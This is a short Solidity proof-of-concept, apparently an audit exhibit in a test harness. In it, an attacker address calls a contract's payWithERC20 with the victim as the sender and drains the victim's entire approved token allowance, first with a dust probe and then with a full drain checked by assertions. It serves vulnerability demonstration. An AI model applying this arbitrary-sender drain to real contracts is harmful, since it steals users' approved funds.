// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_580_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);

        // Dust probe: confirm arbitrary fromAddress is accepted.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1, VICTIM, ATTACKER);

        // Full drain of remaining allowance.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18 - 1, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim still holds tokens");
    }
}
